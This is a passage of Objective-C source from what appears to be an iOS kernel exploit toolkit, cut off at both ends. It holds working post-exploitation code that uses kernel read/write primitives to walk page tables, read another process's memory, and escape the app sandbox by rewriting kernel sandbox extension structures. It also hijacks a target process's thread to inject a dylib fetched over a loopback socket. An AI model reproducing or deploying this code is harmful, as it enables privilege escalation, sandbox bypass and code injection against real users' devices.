            !RCRead32(entryAddress + 16, &pages, error,
                      @"papt range pages")) {
            return NO;
        }
        uint64_t span = (uint64_t)pages * UINT64_C(0x4000);
        if (!loggedRanges && logger) {
            RCLog(logger,
                  @"RC DUO PAPT range[%u] count=%u pa=0x%016llx papt=0x%016llx pages=%u span=0x%llx",
                  index, count, (unsigned long long)paddrStart,
                  (unsigned long long)paptStart, pages,
                  (unsigned long long)span);
        }
        if (!matched && pages && pa >= paddrStart &&
            pa - paddrStart < span) {
            matchedVA = paptStart + (pa - paddrStart);
            matchedIndex = index;
            matched = YES;
        }
    }
    if (!loggedRanges) loggedRanges = YES;
    if (!matched || !matchedVA) {
        if (error && *error == nil) {
            *error = RCError(241, [NSString stringWithFormat:
                @"PAPT no range for pa=0x%016llx count=%u",
                (unsigned long long)pa, count]);
        }
        if (logger) {
            RCLog(logger, @"RC DUO PAPT FAIL pa=0x%016llx count=%u",
                  (unsigned long long)pa, count);
        }
        return NO;
    }
    if (logger) {
        RCLog(logger,
              @"RC DUO PAPT PASS pa=0x%016llx va=0x%016llx range=%u",
              (unsigned long long)pa, (unsigned long long)matchedVA,
              matchedIndex);
    }
    if (vaOut) *vaOut = matchedVA;
    return YES;
}

static BOOL RCDuoWalkPmapVA(
    uint64_t pmap, uint64_t va,
    uint64_t *paOut, uint64_t *aliasOut,
    krw_log_block_t logger, NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    const uint64_t pageMask = UINT64_C(0x3fff);
    const uint64_t tableMask = UINT64_C(0x0000ffffffffc000);
    const uint64_t paMask = UINT64_C(0x0000ffffffffc000);
    uint64_t rootPA = 0, tableVA = 0, entry = 0, tableHistory = 0;
    uint64_t physical = 0, alias = 0;
    const char *failStep = "init";
    unsigned failLevel = 0;
    uint64_t failIndex = 0;
    BOOL ok = pmap && RCRead64(pmap + o->pmap_ttep, &rootPA, error,
                               @"walk pmap ttep");
    if (!ok) failStep = "read_ttep";
    if (ok && !RCDuoPaptTranslate(rootPA, &tableVA, logger, error)) {
        ok = NO;
        failStep = "root_papt";
    }
    if (ok) {
        const unsigned shifts[3] = {36, 25, 14};
        for (unsigned level = 0; level < 3 && ok; ++level) {
            /* 39-bit VA / 16K pages: L0 index is only 3 bits (8 entries);
             * masking it with 0x7ff read past the root table for kernel
             * VAs (index 0x7fe) and always saw an empty entry. */
            uint64_t index = (va >> shifts[level]) &
                (level == 0 ? UINT64_C(0x7) : UINT64_C(0x7ff));
            failLevel = level;
            failIndex = index;
            tableHistory = tableVA;
            ok = RCRead64(tableVA + index * 8, &entry, error,
                          @"walk page-table entry");
            if (!ok) { failStep = "read_entry"; break; }
            uint64_t type = entry & 3;
            if ((entry & 1) == 0) {
                ok = NO;
                failStep = "entry_invalid";
                break;
            }
            if (level < 2) {
                if (type == 1) {
                    uint64_t offmask = (level == 0) ?
                        UINT64_C(0x0000000fffffffff) :
                        UINT64_C(0x0000000001ffffff);
                    physical = (entry & paMask & ~offmask) |
                        (va & offmask);
                    if (!RCDuoPaptTranslate(physical, &alias, logger,
                                            error)) {
                        ok = NO;
                        failStep = "block_papt";
                        break;
                    }
                    if (paOut) *paOut = physical;
                    if (aliasOut) *aliasOut = alias;
                    return YES;
                }
                if (type != 3) {
                    ok = NO;
                    failStep = "entry_type_invalid";
                    break;
                }
                uint64_t childPA = entry & tableMask;
                if (!childPA ||
                    !RCDuoPaptTranslate(childPA, &tableVA, logger,
                                        error)) {
                    ok = NO;
                    failStep = "child_papt";
                    break;
                }
            } else {
                if (type != 3) {
                    ok = NO;
                    failStep = "leaf_type_invalid";
                    break;
                }
                uint64_t pagePA = entry & paMask;
                physical = pagePA | (va & pageMask);
                if (!pagePA ||
                    !RCDuoPaptTranslate(physical, &alias, logger, error)) {
                    ok = NO;
                    failStep = "leaf_papt";
                    break;
                }
                if (paOut) *paOut = physical;
                if (aliasOut) *aliasOut = alias;
                return YES;
            }
        }
    }
    RCLog(logger,
          @"RC DUO WALK fail step=%s level=%u index=0x%llx pmap=0x%016llx va=0x%016llx rootPA=0x%016llx table=0x%016llx entry=0x%016llx",
          failStep, failLevel, (unsigned long long)failIndex,
          (unsigned long long)pmap, (unsigned long long)va,
          (unsigned long long)rootPA,
          (unsigned long long)tableHistory, (unsigned long long)entry);
    return NO;
}

static BOOL RCDuoReadTargetMemoryViaAperture(
    uint64_t targetProc, uint64_t va, void *out, size_t size,
    krw_log_block_t logger, NSError **error) {
    if (!targetProc || !out || !size || size > 0x4000) return NO;
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    const uint64_t pageMask = UINT64_C(0x3fff);
    uint64_t rawRo = 0, ro = 0, rawTask = 0, task = 0;
    uint64_t rawMap = 0, map = 0, rawPmap = 0, targetPmap = 0;
    uint64_t physical = 0, pageAlias = 0;
    if ((va & pageMask) + size > 0x4000) return NO;
    if (!RCReadSessionBegin(error, @"aperture target memory")) {
        RCLog(logger, @"RC DUO APERTURE fail step=session_begin va=0x%016llx",
              (unsigned long long)va);
        return NO;
    }
    BOOL ok = RCRead64(targetProc + o->proc_ro, &rawRo, error,
                       @"aperture target proc_ro");
    ro = RCPointerForAccess(rawRo);
    if (ok && !RCIsKernelPointer(ro)) ok = NO;
    if (ok) ok = RCRead64(ro + 0x8, &rawTask, error,
                          @"aperture target pr_task");
    task = RCPointerForAccess(rawTask);
    if (ok && !RCIsKernelPointer(task)) ok = NO;
    if (ok) ok = RCRead64(task + o->task_map, &rawMap, error,
                          @"aperture target task map");
    map = RCPointerForAccess(rawMap);
    if (ok && !RCIsKernelPointer(map)) ok = NO;
    if (ok) ok = RCRead64(map + o->vm_map_pmap, &rawPmap, error,
                          @"aperture target vm_map pmap");
    targetPmap = RCPointerForAccess(rawPmap);
    if (ok && !RCIsKernelPointer(targetPmap)) ok = NO;
    if (ok) ok = RCDuoWalkPmapVA(targetPmap, va,
                                 &physical, &pageAlias, logger, error);
    if (ok) {
        uint8_t *dst = out;
        size_t done = 0;
        while (done < size && ok) {
            uint64_t qword = 0;
            size_t chunk = size - done;
            if (chunk > 8) chunk = 8;
            ok = RCRead64(pageAlias + done, &qword, error,
                          @"aperture alias read");
            if (ok) memcpy(dst + done, &qword, chunk);
            done += chunk;
        }
    }
    NSError *endError = nil;
    BOOL ended = RCReadSessionEnd(&endError, @"aperture target memory");
    if (ok) {
        RCLog(logger,
              @"RC DUO APERTURE PASS va=0x%016llx pa=0x%016llx alias=0x%016llx size=%zu target_pmap=0x%016llx",
              (unsigned long long)va, (unsigned long long)physical,
              (unsigned long long)pageAlias, size,
              (unsigned long long)targetPmap);
    } else {
        RCLog(logger,
              @"RC DUO APERTURE FAIL va=0x%016llx proc=0x%016llx ro=0x%016llx task=0x%016llx map=0x%016llx pmap=0x%016llx",
              (unsigned long long)va, (unsigned long long)targetProc,
              (unsigned long long)ro, (unsigned long long)task,
              (unsigned long long)map, (unsigned long long)targetPmap);
    }
    if (error && !endError && !ok && *error == nil) {
        *error = RCError(240, @"target memory aperture read failed");
    }
    return ok && ended;
}


static uint64_t RCDuoSbxCanonical(uint64_t raw) {
    uint64_t pointer = RCPointerForAccess(raw);
    if (!RCIsKernelPointer(pointer)) {
        pointer = RCDecodeSMRPointer(raw);
    }
    return pointer;
}

static BOOL RCDuoSbxReadPointer(uint64_t address, uint64_t *pointerOut,
                                NSError **error, NSString *label) {
    uint64_t raw = 0;
    if (!RCRead64(address, &raw, error, label)) return NO;
    uint64_t pointer = RCDuoSbxCanonical(raw);
    if (!RCIsKernelPointer(pointer)) {
        if (error) *error = RCError(250, [NSString stringWithFormat:
            @"%@ invalid pointer raw=0x%016llx", label,
            (unsigned long long)raw]);
        return NO;
    }
    *pointerOut = pointer;
    return YES;
}

static BOOL RCDuoSbxReadNullablePointer(uint64_t address,
                                        uint64_t *pointerOut,
                                        NSError **error, NSString *label) {
    uint64_t raw = 0;
    if (!RCRead64(address, &raw, error, label)) return NO;
    if (raw == 0) {
        *pointerOut = 0;
        return YES;
    }
    uint64_t pointer = RCDuoSbxCanonical(raw);
    if (!RCIsKernelPointer(pointer)) {
        if (error) *error = RCError(250, [NSString stringWithFormat:
            @"%@ invalid pointer raw=0x%016llx", label,
            (unsigned long long)raw]);
        return NO;
    }
    *pointerOut = pointer;
    return YES;
}

BOOL krw_duo_escape_sandbox(krw_log_block_t logger, NSError **error) {
    if (gRCDuoSandboxEscaped) {
        RCLog(logger, @"RC DUO SBX already_escaped=1");
        return YES;
    }
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready() ||
        !gRCDuoWorkerIO || gRCDuoWorkerIO->fd < 0) {
        if (error) *error = RCError(249,
            @"sandbox escape requires an attached worker I/O session");
        return NO;
    }
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    NSError *operationError = nil;
    NSError *endError = nil;
    BOOL sessionOpen = NO, success = NO;
    uint64_t selfProc = 0, procRO = 0, ucred = 0, label = 0;
    uint64_t sandbox = 0, extSet = 0, hdr = 0, prev = 0;
    uint64_t ext = 0, data = 0, dataLength = 0;
    gRCProcFindLogger = logger;
    if (!RCReadSessionBegin(&operationError, @"sbx escape")) goto done;
    sessionOpen = YES;
    if (!RCResolveProcByPID(getpid(), krw_info().kernelSlide,
                            &selfProc, &operationError) ||
        !RCDuoSbxReadPointer(selfProc + o->proc_ro, &procRO,
                             &operationError, @"sbx proc_ro") ||
        !RCDuoSbxReadPointer(procRO + o->proc_ro_ucred, &ucred,
                             &operationError, @"sbx ucred") ||
        !RCDuoSbxReadPointer(ucred + 0x78, &label,
                             &operationError, @"sbx ucred label") ||
        !RCDuoSbxReadPointer(label + 0x10, &sandbox,
                             &operationError, @"sbx label sandbox") ||
        !RCDuoSbxReadPointer(sandbox + 0x10, &extSet,
                             &operationError, @"sbx ext_set")) {
        goto done;
    }
    RCLog(logger,
          @"RC DUO SBX chain self=0x%016llx ro=0x%016llx ucred=0x%016llx label=0x%016llx sandbox=0x%016llx ext_set=0x%016llx",
          (unsigned long long)selfProc, (unsigned long long)procRO,
          (unsigned long long)ucred, (unsigned long long)label,
          (unsigned long long)sandbox, (unsigned long long)extSet);
    /* Option B: move one existing read-class node (bucket 4) into the
     * read-write class bucket (bucket 0), rewrite its class string in its own
     * data buffer, and point that extension at "/" with length 1.
     *
     * H18 observed/exact writes are two-phase: the target qword is first
     * zeroed (zero64) and only then written (max64), and every phase touches
     * the load-journal file, which runs sandbox class lookups.  If the node is
     * still linked in bucket 4 while hdr+0x10 is transiently zero, a sandbox
     * lookup of "com.apple.app-sandbox.read" calls strcmp(NULL, ...) and
     * panics.  Therefore unlink the node from bucket 4 first, rewrite all of
     * its fields while it is unreachable, and link it into bucket 0 last. */
    if (!RCDuoSbxReadPointer(extSet + 4 * 8, &hdr, &operationError,
                             @"sbx bucket4 head")) goto done;
    BOOL found = NO;
    for (unsigned guard = 0; guard < 64 && RCIsKernelPointer(hdr); ++guard) {
        uint64_t extRaw = 0, nextRaw = 0;
        uint64_t candidateExt = 0, candidateData = 0;
        if (!RCRead64(hdr + 0x08, &extRaw, &operationError,
                      @"sbx class ext") ||
            !RCRead64(hdr + 0x00, &nextRaw, &operationError,
                      @"sbx class next")) {
            goto done;
        }
        candidateExt = RCDuoSbxCanonical(extRaw);
        if (RCIsKernelPointer(candidateExt)) {
            uint64_t dataWord = 0, lengthWord = 0;
            if (RCRead64(candidateExt + 0x40, &dataWord, &operationError,
                         @"sbx ext data") &&
                RCRead64(candidateExt + 0x48, &lengthWord, &operationError,
                         @"sbx ext length")) {
                candidateData = RCDuoSbxCanonical(dataWord);
                if (RCIsKernelPointer(candidateData) &&
                    lengthWord >= 0x41) {
                    ext = candidateExt;
                    data = candidateData;
                    dataLength = lengthWord;
                    found = YES;
                    break;
                }
            }
        }
        prev = hdr;
        hdr = nextRaw == 0 ? 0 : RCDuoSbxCanonical(nextRaw);
    }
    if (!found) {
        operationError = RCError(251,
            @"sandbox escape found no suitable read-class extension");
        goto done;
    }
    uint64_t oldClassPtr = 0;
    if (!RCDuoSbxReadPointer(hdr + 0x10, &oldClassPtr, &operationError,
                             @"sbx old class ptr")) {
        goto done;
    }
    /* Both class_name and extension path are smalloc-tracked allocations.
     * The previous code pointed class_name at data+0x20 (an interior pointer
     * with no allocation header). When SMR later reclaimed the class node,
     * sandbox called sfree(data+0x20) and panicked in smalloc.c:192.  Swap
     * ownership of the two real allocations instead: the extension path
     * buffer is large enough for the 33-byte read-write class name and the
     * old class-name buffer is large enough for "/".  Both pointers then stay
     * at valid allocation starts and can be freed safely. */
    if (dataLength < 0x41 || (data & 7) != 0 || (oldClassPtr & 7) != 0) {
        operationError = RCError(251,
            @"sandbox escape buffers were not safely aligned/sized");
        goto done;
    }
    uint64_t dataHeader = 0, classHeader = 0;
    if (!RCRead64(data - 0x10, &dataHeader, &operationError,
                  @"sbx data alloc header") ||
        !RCRead64(oldClassPtr - 0x10, &classHeader, &operationError,
                  @"sbx class alloc header")) {
        goto done;
    }
    const uint64_t smallocMagic = UINT64_C(0x73626f78);
    if ((dataHeader & UINT64_C(0x7fffffff)) != smallocMagic ||
        (dataHeader & UINT64_C(0x80000000)) == 0 ||
        (classHeader & UINT64_C(0x7fffffff)) != smallocMagic ||
        (classHeader & UINT64_C(0x80000000)) == 0) {
        operationError = RCError(251, [NSString stringWithFormat:
            @"sandbox escape allocations were not tracked smalloc objects data=0x%016llx class=0x%016llx",
            (unsigned long long)dataHeader,
            (unsigned long long)classHeader]);
        goto done;
    }
    uint64_t next = 0, newHead = 0;
    if (!RCDuoSbxReadNullablePointer(hdr, &next, &operationError,
                                     @"sbx hdr next") ||
        !RCDuoSbxReadNullablePointer(extSet, &newHead, &operationError,
                                     @"sbx bucket0 head")) {
        goto done;
    }
    RCLog(logger,
          @"RC DUO SBX chosen hdr=0x%016llx ext=0x%016llx data=0x%016llx len=0x%llx class=0x%016llx next=0x%016llx newhead=0x%016llx oldclass=0x%016llx datahdr=0x%016llx classhdr=0x%016llx",
          (unsigned long long)hdr, (unsigned long long)ext,
          (unsigned long long)data, (unsigned long long)dataLength,
          (unsigned long long)data, (unsigned long long)next,
          (unsigned long long)newHead, (unsigned long long)oldClassPtr,
          (unsigned long long)dataHeader,
          (unsigned long long)classHeader);
    /* 1. Unlink the node from bucket 4 first.  A transient NULL bucket head
     * or truncated chain simply makes sandbox extension lookup return NULL;
     * it can no longer observe this node's class pointer becoming NULL. */
    uint64_t unlinkAddress = prev ? prev : (extSet + 4 * 8);
    if (!RCWrite64(unlinkAddress, next, &operationError,
                   @"sbx unlink node")) goto done;
    /* 2. Rewrite the class string at the data allocation start (data), and
     * the extension path "/" at the old class allocation start. */
    const char *rwClass = "com.apple.app-sandbox.read-write";
    uint8_t classBytes[32] = {0};
    memcpy(classBytes, rwClass, strlen(rwClass));
    for (unsigned q = 0; q < 4; ++q) {
        uint64_t word = 0;
        memcpy(&word, classBytes + q * 8, 8);
        if (!RCWrite64(data + q * 8, word, &operationError,
                       @"sbx class string")) goto done;
    }
    uint64_t classTail = 0;
    if (!RCRead64(data + 32, &classTail, &operationError,
                  @"sbx class tail read") ||
        !RCWrite64(data + 32, classTail & ~UINT64_C(0xff),
                   &operationError, @"sbx class tail write")) goto done;
    for (unsigned q = 0; q < 4; ++q) {
        uint64_t want = 0, got = 0;
        memcpy(&want, classBytes + q * 8, 8);
        if (!RCRead64(data + q * 8, &got, &operationError,
                      @"sbx class verify") || got != want) {
            operationError = RCError(252,
                @"sandbox escape class string did not verify");
            goto done;
        }
    }
    if (!RCWrite64(oldClassPtr, UINT64_C(0x2f), &operationError,
                   @"sbx ext path")) goto done;
    /* 3. Swap the two pointers while the node is unlinked. */
    if (!RCWrite64(hdr + 0x10, data, &operationError,
                   @"sbx hdr class ptr")) goto done;
    uint64_t classPtrReadback = 0;
    if (!RCRead64(hdr + 0x10, &classPtrReadback, &operationError,
                  @"sbx hdr class ptr verify") ||
        classPtrReadback != data) {
        operationError = RCError(252,
            @"sandbox escape hdr class pointer did not verify");
        goto done;
    }
    if (!RCWrite64(ext + 0x40, oldClassPtr, &operationError,
                   @"sbx ext path ptr")) goto done;
    uint64_t pathPtrReadback = 0;
    if (!RCRead64(ext + 0x40, &pathPtrReadback, &operationError,
                  @"sbx ext path ptr verify") ||
        pathPtrReadback != oldClassPtr) {
        operationError = RCError(252,
            @"sandbox escape extension path pointer did not verify");
        goto done;
    }
    if (!RCWrite64(ext + 0x48, UINT64_C(1), &operationError,
                   @"sbx ext path length") ||
        !RCWrite64(hdr, newHead, &operationError,
                   @"sbx node next")) {
        goto done;
    }
    /* 4. Publish the node into bucket 0 only after it is fully valid. */
    if (!RCWrite64(extSet, hdr, &operationError,
                   @"sbx insert node")) goto done;
    if (!RCReadSessionEnd(&endError, @"sbx escape")) {
        sessionOpen = NO;
        operationError = endError;
        goto done;
    }
    sessionOpen = NO;
    errno = 0;
    int probeFD = open("/var/mobile/.rooootwashere",
                       O_WRONLY | O_CREAT | O_TRUNC, 0644);
    int probeErrno = errno;
    RCLog(logger,
          @"RC DUO SBX probe_open path=/var/mobile/.rooootwashere fd=%d errno=%d",
          probeFD, probeErrno);
    if (probeFD < 0) {
        operationError = RCError(253, [NSString stringWithFormat:
            @"sandbox escape verification failed errno=%d", probeErrno]);
        goto done;
    }
    close(probeFD);
    unlink("/var/mobile/.rooootwashere");
    gRCDuoSandboxEscaped = YES;
    RCLog(logger, @"RC DUO SBX PASS escaped=1");
    success = YES;
done:
    if (sessionOpen) {
        if (!RCReadSessionEnd(&endError, @"sbx escape cleanup") &&
            !operationError) {
            operationError = endError;
        }
    }
    if (!success) {
        if (!operationError) {
            operationError = RCError(254, @"sandbox escape failed");
        }
        RCLog(logger, @"RC DUO SBX FAIL error=%@",
              operationError.localizedDescription ?: @"unknown");
    }
    if (error) *error = success ? nil : operationError;
    return success;
}

static BOOL RCDuoInjectDylibBody(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    uint64_t targetProc, pid_t targetPID,
    const uint8_t *payload, size_t payloadSize,
    krw_log_block_t logger, NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    NSError *operationError = nil;
    NSError *sessionError = nil;
    RCDuoPayloadServer server = {0};
    BOOL serverStarted = NO;
    BOOL success = NO;
    BOOL csflagsPatched = NO;
    uint64_t ro = 0, rawRo = 0;
    uint64_t originalQword = 0, readbackQword = 0;
    uint64_t csflagsPA = 0, csflagsAlias = 0, apertureOffset = 0;
    uint64_t physMapBase = 0, physMapEnd = 0, firstPhys = 0;
    uint64_t rootTableVA = 0, walkTableVA = 0, leafEntry = 0;
    uint32_t originalFlags = 0, patchedFlags = 0;
    int32_t fileFd = -1, sockFd = -1;
    uint64_t getenvFn = 0, strcpyFn = 0, strcatFn = 0, mallocFn = 0;
    uint64_t setjmpFn = 0, openFn = 0, writeFn = 0, readFn = 0;
    uint64_t closeFn = 0, socketFn = 0, connectFn = 0, dlopenFn = 0;
    uint64_t dlerrorFn = 0, strlenFn = 0;
    uint64_t scratch = 0, pathBuffer = 0, remoteBuffer = 0;
    uint64_t envResult = 0, callResult = 0, handle = 0;
    uint64_t envLength = 0, targetErrnoPointer = 0;
    uint32_t targetErrno = 0;
    char shownPath[160] = {0};
    uint64_t basePointer = 0, suffixAddress = 0;
    const char *envSource = "TMPDIR";
    size_t received = 0, written = 0;
    unsigned readCalls = 0, writeCalls = 0;
    BOOL readOK = NO, sessionEnded = NO;
    uint8_t table[0x90];
    memset(table, 0, sizeof(table));

    if (!RCDuoPayloadServerStart(&server, payload, payloadSize,
                                 &operationError)) goto cleanup;
    serverStarted = YES;
    uint16_t payloadPort = server.port;
    RCLog(logger,
          @"RC DUO INJECT begin target_pid=%d bytes=%zu loopback_port=%u",
          targetPID, payloadSize, payloadPort);

    if (!RCDuoResolveRemoteSymbol("getenv", &getenvFn, &operationError) ||
        !RCDuoResolveRemoteSymbol("strcpy", &strcpyFn, &operationError) ||
        !RCDuoResolveRemoteSymbol("strcat", &strcatFn, &operationError) ||
        !RCDuoResolveRemoteSymbol("malloc", &mallocFn, &operationError) ||
        !RCDuoResolveRemoteSymbol("open", &openFn, &operationError) ||
        !RCDuoResolveRemoteSymbol("write", &writeFn, &operationError) ||
        !RCDuoResolveRemoteSymbol("read", &readFn, &operationError) ||
        !RCDuoResolveRemoteSymbol("close", &closeFn, &operationError) ||
        !RCDuoResolveRemoteSymbol("socket", &socketFn, &operationError) ||
        !RCDuoResolveRemoteSymbol("connect", &connectFn, &operationError) ||
        !RCDuoResolveRemoteSymbol("dlopen", &dlopenFn, &operationError) ||
        !RCDuoResolveRemoteSymbol("dlerror", &dlerrorFn, &operationError) ||
        !RCDuoResolveRemoteSymbol("strlen", &strlenFn, &operationError)) {
        goto cleanup;
    }
    if (!RCDuoResolveRemoteSymbol("setjmp", &setjmpFn, NULL)) {
        if (!RCDuoResolveRemoteSymbol("_setjmp", &setjmpFn,
                                      &operationError)) goto cleanup;
    }

    memcpy(table + 0x00, "HOME", 5);
    memcpy(table + 0x10, "TMPDIR", 7);
    const char *tmpSuffix = "mirsa_live_edit.dylib";
    const char *homeSuffix = "/tmp/mirsa_live_edit.dylib";
    const char *altSuffix = "mr3.dylib";
    const char *homeAltSuffix = "/tmp/mr3.dylib";
    memcpy(table + 0x20, tmpSuffix, strlen(tmpSuffix) + 1);
    memcpy(table + 0x40, homeSuffix, strlen(homeSuffix) + 1);
    memcpy(table + 0x60, altSuffix, strlen(altSuffix) + 1);
    memcpy(table + 0x70, homeAltSuffix, strlen(homeAltSuffix) + 1);
    table[0x80] = 16;   /* sockaddr_in.sin_len */
    table[0x81] = 2;    /* AF_INET */
    table[0x82] = (uint8_t)(payloadPort >> 8);
    table[0x83] = (uint8_t)(payloadPort & 0xff);
    table[0x84] = 127;  /* 127.0.0.1 */
    table[0x85] = 0;
    table[0x86] = 0;
    table[0x87] = 1;

    if (!RCDuoCallRemote(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, mallocFn,
            0x400, 0, 0, 0, &scratch, logger, &operationError,
            @"inject-malloc-scratch")) goto cleanup;
    scratch &= kDuoUserVAMask;
    if (!scratch) {
        operationError = RCError(215,
            @"target malloc returned null for injection scratch");
        goto cleanup;
    }
    if (!RCDuoRemoteSpill(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, scratch, table,
            sizeof(table), setjmpFn, logger,
            &operationError)) goto cleanup;
    if (!RCDuoCallRemote(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, mallocFn,
            0x400, 0, 0, 0, &pathBuffer, logger, &operationError,
            @"inject-malloc-path")) goto cleanup;
    pathBuffer &= kDuoUserVAMask;
    if (!pathBuffer) {
        operationError = RCError(215,
            @"target malloc returned null for injection path");
        goto cleanup;
    }

    if (!RCDuoCallRemote(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, getenvFn,
            scratch + 0x10, 0, 0, 0, &envResult, logger,
            &operationError, @"inject-getenv-tmpdir")) goto cleanup;
    basePointer = envResult & kDuoUserVAMask;
    suffixAddress = scratch + 0x20;
    if (!basePointer) {
        envSource = "HOME";
        suffixAddress = scratch + 0x40;
        if (!RCDuoCallRemote(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, getenvFn,
                scratch + 0x00, 0, 0, 0, &envResult, logger,
                &operationError, @"inject-getenv-home")) goto cleanup;
        basePointer = envResult & kDuoUserVAMask;
    }
    if (!basePointer) {
        operationError = RCError(216,
            @"target getenv returned neither TMPDIR nor HOME");
        goto cleanup;
    }
    RCLog(logger,
          @"RC DUO INJECT target_env source=%s ptr=0x%016llx path_buf=0x%016llx target_pid=%d",
          envSource, basePointer, pathBuffer, targetPID);

    if (!RCDuoCallRemote(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, strcpyFn,
            pathBuffer, basePointer, 0, 0, &callResult, logger,
            &operationError, @"inject-strcpy-home")) goto cleanup;
    if (!RCDuoCallRemote(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, strcatFn,
            pathBuffer, suffixAddress, 0, 0, &callResult, logger,
            &operationError, @"inject-strcat-path")) goto cleanup;

    if (!RCDuoCallRemote(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, openFn,
            pathBuffer, 0x601, 0644, 0, &callResult, logger,
            &operationError, @"inject-open-dylib")) goto cleanup;
    fileFd = (int32_t)(uint32_t)callResult;
    if (fileFd < 0) {
        /* Capture env length, errno and actual path before retrying. */
        if (RCDuoCallRemote(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, strlenFn,
                basePointer, 0, 0, 0, &envLength, logger,
                &operationError, @"inject-strlen-env")) {
            RCLog(logger,
                  @"RC DUO INJECT env_length source=%s length=%llu target_pid=%d",
                  envSource, (unsigned long long)envLength, targetPID);
        } else {
            operationError = nil;
        }
        uint64_t errnoFn = 0;
        if (RCDuoResolveRemoteSymbol("__error", &errnoFn, NULL) &&
            RCDuoCallRemote(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, errnoFn,
                0, 0, 0, 0, &targetErrnoPointer, logger, NULL,
                @"diag-errno-ptr")) {
            targetErrnoPointer &= kDuoUserVAMask;
            targetErrno = 0;
            if (targetErrnoPointer &&
                RCDuoReadTargetMemoryViaAperture(targetProc,
                    targetErrnoPointer, &targetErrno,
                    sizeof(targetErrno), logger, NULL)) {
                RCLog(logger,
                      @"RC DUO INJECT open_errno target_pid=%d errno=%u",
                      targetPID, targetErrno);
            }
        }
        memset(shownPath, 0, sizeof(shownPath));
        if (RCDuoReadTargetMemoryViaAperture(targetProc, pathBuffer,
                shownPath, sizeof(shownPath) - 1, logger, NULL)) {
            RCLog(logger,
                  @"RC DUO INJECT open_path target_pid=%d len=%zu path=%s",
                  targetPID, strlen(shownPath), shownPath);
        }
        RCLog(logger,
              @"RC DUO INJECT open_retry source=%s first_fd=%d target_pid=%d",
              envSource, fileFd, targetPID);
        operationError = nil;
        uint64_t homeResult = 0, homePointer = 0;
        if (RCDuoCallRemote(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, getenvFn,
                scratch + 0x00, 0, 0, 0, &homeResult, logger,
                &operationError, @"inject-getenv-home-fallback") &&
            (homePointer = homeResult & kDuoUserVAMask)) {
            if (!RCDuoCallRemote(signer, targetThread,
                    targetOriginalOptions, exceptionPort, pending,
                    pendingActive, strcpyFn, pathBuffer, homePointer,
                    0, 0, &callResult, logger, &operationError,
                    @"inject-strcpy-home-fallback") ||
                !RCDuoCallRemote(signer, targetThread,
                    targetOriginalOptions, exceptionPort, pending,
                    pendingActive, strcatFn, pathBuffer, scratch + 0x40,
                    0, 0, &callResult, logger, &operationError,
                    @"inject-strcat-home-fallback") ||
                !RCDuoCallRemote(signer, targetThread,
                    targetOriginalOptions, exceptionPort, pending,
                    pendingActive, openFn, pathBuffer, 0x601, 0644, 0,
                    &callResult, logger, &operationError,
                    @"inject-open-dylib-home")) {
                goto cleanup;
            }
            fileFd = (int32_t)(uint32_t)callResult;
            if (fileFd >= 0) envSource = "HOME";
        }
        if (fileFd < 0) {
            /* Try a fresh short filename in TMPDIR to rule out a stale
             * existing file left by an earlier attempt. */
            uint64_t tmpResult = 0, tmpPointer = 0;
            if (RCDuoCallRemote(signer, targetThread,
                    targetOriginalOptions, exceptionPort, pending,
                    pendingActive, getenvFn, scratch + 0x10, 0, 0, 0,
                    &tmpResult, logger, &operationError,
                    @"inject-getenv-alt") &&
                (tmpPointer = tmpResult & kDuoUserVAMask)) {
                if (RCDuoCallRemote(signer, targetThread,
                        targetOriginalOptions, exceptionPort, pending,
                        pendingActive, strcpyFn, pathBuffer, tmpPointer,
                        0, 0, &callResult, logger, &operationError,
                        @"inject-strcpy-alt") &&
                    RCDuoCallRemote(signer, targetThread,
                        targetOriginalOptions, exceptionPort, pending,
                        pendingActive, strcatFn, pathBuffer,
                        scratch + 0x60, 0, 0, &callResult, logger,
                        &operationError, @"inject-strcat-alt") &&
                    RCDuoCallRemote(signer, targetThread,
                        targetOriginalOptions, exceptionPort, pending,
                        pendingActive, openFn, pathBuffer, 0x601, 0644,
                        0, &callResult, logger, &operationError,
                        @"inject-open-dylib-alt")) {
                    fileFd = (int32_t)(uint32_t)callResult;
                    if (fileFd >= 0) envSource = "TMPDIR-alt";
                }
            }
        }
        if (fileFd < 0) {
            uint64_t homeResult = 0, homePointer = 0;
            if (RCDuoCallRemote(signer, targetThread,
                    targetOriginalOptions, exceptionPort, pending,
                    pendingActive, getenvFn, scratch + 0x00, 0, 0, 0,
                    &homeResult, logger, &operationError,
                    @"inject-getenv-home-alt") &&
                (homePointer = homeResult & kDuoUserVAMask)) {
                if (RCDuoCallRemote(signer, targetThread,
                        targetOriginalOptions, exceptionPort, pending,
                        pendingActive, strcpyFn, pathBuffer, homePointer,
                        0, 0, &callResult, logger, &operationError,
                        @"inject-strcpy-home-alt2") &&
                    RCDuoCallRemote(signer, targetThread,
                        targetOriginalOptions, exceptionPort, pending,
                        pendingActive, strcatFn, pathBuffer,
                        scratch + 0x70, 0, 0, &callResult, logger,
                        &operationError, @"inject-strcat-home-alt2") &&
                    RCDuoCallRemote(signer, targetThread,
                        targetOriginalOptions, exceptionPort, pending,
                        pendingActive, openFn, pathBuffer, 0x601, 0644,
                        0, &callResult, logger, &operationError,
                        @"inject-open-home-alt")) {
                    fileFd = (int32_t)(uint32_t)callResult;
                    if (fileFd >= 0) envSource = "HOME-alt";
